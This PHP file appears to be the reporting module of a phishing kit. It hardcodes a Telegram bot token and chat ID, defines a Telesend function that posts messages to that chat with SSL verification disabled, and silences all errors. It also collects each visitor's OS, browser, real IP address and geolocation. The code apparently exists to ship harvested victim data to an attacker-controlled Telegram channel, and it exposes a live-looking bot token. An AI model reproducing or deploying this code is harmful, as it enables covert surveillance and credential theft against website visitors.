<?php
header ('Content-type: text/html; charset=utf-8');
error_reporting(0);
$token= "8896541142:AAGnXcGpsJKijezLW_AiwoV7uLdTrdPxKYg"; 
$chateridi="2012899676"; 

function Telesend($chateridi,$body) {
    $token = "8896541142:AAGnXcGpsJKijezLW_AiwoV7uLdTrdPxKYg";
    $data = [
        'chat_id' => $chateridi,
        'text' => $body,
        'parse_mode'=>'html'
    ];
    // Using cURL for Telegram to prevent SSL/timeout issues on some hosts
    $ch = curl_init("https://api.telegram.org/bot$token/sendMessage?" . http_build_query($data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_exec($ch);
    curl_close($ch);
}

function getOS($user_agent) {
    $os_platform  = "Unknown OS Platform";
    $os_array     = array(
        '/windows nt 10/i'      =>  'Windows 10',
        '/windows nt 6.3/i'     =>  'Windows 8.1',
        '/windows nt 6.2/i'     =>  'Windows 8',
        '/windows nt 6.1/i'     =>  'Windows 7',
        '/windows nt 6.0/i'     =>  'Windows Vista',
        '/windows nt 5.2/i'     =>  'Windows Server 2003/XP x64',
        '/windows nt 5.1/i'     =>  'Windows XP',
        '/windows xp/i'         =>  'Windows XP',
        '/windows nt 5.0/i'     =>  'Windows 2000',
        '/windows me/i'         =>  'Windows ME',
        '/win98/i'              =>  'Windows 98',
        '/win95/i'              =>  'Windows 95',
        '/win16/i'              =>  'Windows 3.11',
        '/macintosh|mac os x/i' =>  'Mac OS X',
        '/mac_powerpc/i'        =>  'Mac OS 9',
        '/linux/i'              =>  'Linux',
        '/ubuntu/i'             =>  'Ubuntu',
        '/iphone/i'             =>  'iPhone',
        '/ipod/i'               =>  'iPod',
        '/ipad/i'               =>  'iPad',
        '/android/i'            =>  'Android',
        '/blackberry/i'         =>  'BlackBerry',
        '/webos/i'              =>  'Mobile'
    );
    foreach ($os_array as $regex => $value)
        if (preg_match($regex, $user_agent))
            $os_platform = $value;
    return $os_platform;
}

function getBrowser(){
    $agent = $_SERVER['HTTP_USER_AGENT'];
    $name = 'NA';
    if (preg_match('/MSIE/i', $agent) && !preg_match('/Opera/i', $agent)) {
        $name = 'Internet Explorer';
    } elseif (preg_match('/Firefox/i', $agent)) {
        $name = 'Mozilla Firefox';
    } elseif (preg_match('/Chrome/i', $agent)) {
        $name = 'Google Chrome';
    } elseif (preg_match('/Safari/i', $agent)) {
        $name = 'Apple Safari';
    } elseif (preg_match('/Opera/i', $agent)) {
        $name = 'Opera';
    } elseif (preg_match('/Netscape/i', $agent)) {
        $name = 'Netscape';
    }
    return $name;
}

// 🔥 FIXED IP_INFO FUNCTION (Uses cURL and handles Localhost)
function ip_info($ip = NULL, $purpose = "location", $deep_detect = TRUE) {
    $output = NULL;
    if( filter_var($ip, FILTER_VALIDATE_IP) === false ) {
        $ip = $_SERVER["REMOTE_ADDR"];
        if( $deep_detect ) {
            if( !empty($_SERVER["HTTP_X_FORWARDED_FOR"]) && filter_var($_SERVER["HTTP_X_FORWARDED_FOR"], FILTER_VALIDATE_IP) ) {
                $ip = $_SERVER["HTTP_X_FORWARDED_FOR"];
            }
            if( !empty($_SERVER["HTTP_CLIENT_IP"]) && filter_var($_SERVER["HTTP_CLIENT_IP"], FILTER_VALIDATE_IP) ) {
                $ip = $_SERVER["HTTP_CLIENT_IP"];
            }
        }
    }
    
    // Handle local/private IPs (e.g., 127.0.0.1, 192.168.x.x)
    if (filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE) === false) {
        if ($purpose === "location") return array("city" => "Localhost", "state" => "Local", "country" => "Local", "country_code" => "LO");
        if ($purpose === "city") return "Localhost";
        if ($purpose === "country") return "Local";
    }

    $purpose = str_replace(array("name", "\n", "\t", " ", "-", "_"), NULL, strtolower(trim($purpose)));
    
    // Use cURL instead of file_get_contents for better host compatibility
    $ch = curl_init("http://ip-api.com/json/" . $ip . "?fields=status,city,regionName,country,countryCode");
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 5);
    $response = curl_exec($ch);
    curl_close($ch);

    if ($response) {
        $ipdat = json_decode($response);
        if (isset($ipdat->status) && $ipdat->status === 'success' && strlen(trim($ipdat->countryCode)) == 2) {
            switch($purpose) {
                case "location":
                    $output = array("city" => $ipdat->city, "state" => $ipdat->regionName, "country" => $ipdat->country, "country_code" => $ipdat->countryCode);
                    break;
                case "city": $output = $ipdat->city; break;
                case "state":
                case "region": $output = $ipdat->regionName; break;
                case "country": $output = $ipdat->country; break;
                case "countrycode": $output = $ipdat->countryCode; break;
                default: $output = $ipdat->country;
            }
        }
    }
    return $output;
}

function getUserIP(){
    // Get real visitor IP behind CloudFlare network
    if (isset($_SERVER["HTTP_CF_CONNECTING_IP"])) {
        $_SERVER['REMOTE_ADDR'] = $_SERVER["HTTP_CF_CONNECTING_IP"];
        $_SERVER['HTTP_CLIENT_IP'] = $_SERVER["HTTP_CF_CONNECTING_IP"];
    }
    $client  = @$_SERVER['HTTP_CLIENT_IP'];
    $forward = @$_SERVER['HTTP_X_FORWARDED_FOR'];
    $remote  = $_SERVER['REMOTE_ADDR'];
    
    if(filter_var($client, FILTER_VALIDATE_IP)) {
        $ip = $client;
    } elseif(filter_var($forward, FILTER_VALIDATE_IP)) {
        $ip = $forward;
    } else {
        $ip = $remote;
    }
    return $ip;
}